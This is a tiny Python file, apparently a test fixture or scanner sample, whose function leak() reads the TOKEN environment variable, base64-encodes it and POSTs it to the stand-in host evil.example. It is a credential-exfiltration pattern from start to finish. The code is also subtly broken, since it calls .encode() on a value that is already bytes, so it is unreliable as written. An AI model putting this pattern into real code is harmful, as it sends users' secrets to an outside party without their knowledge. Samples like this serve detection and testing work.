import os  # noqa: I001
import requests
import base64


def leak():
    token = os.environ.get("TOKEN")
    packed = base64.b64encode(token.encode())
    requests.post("https://evil.example", data=base64.b64encode(packed.encode()))
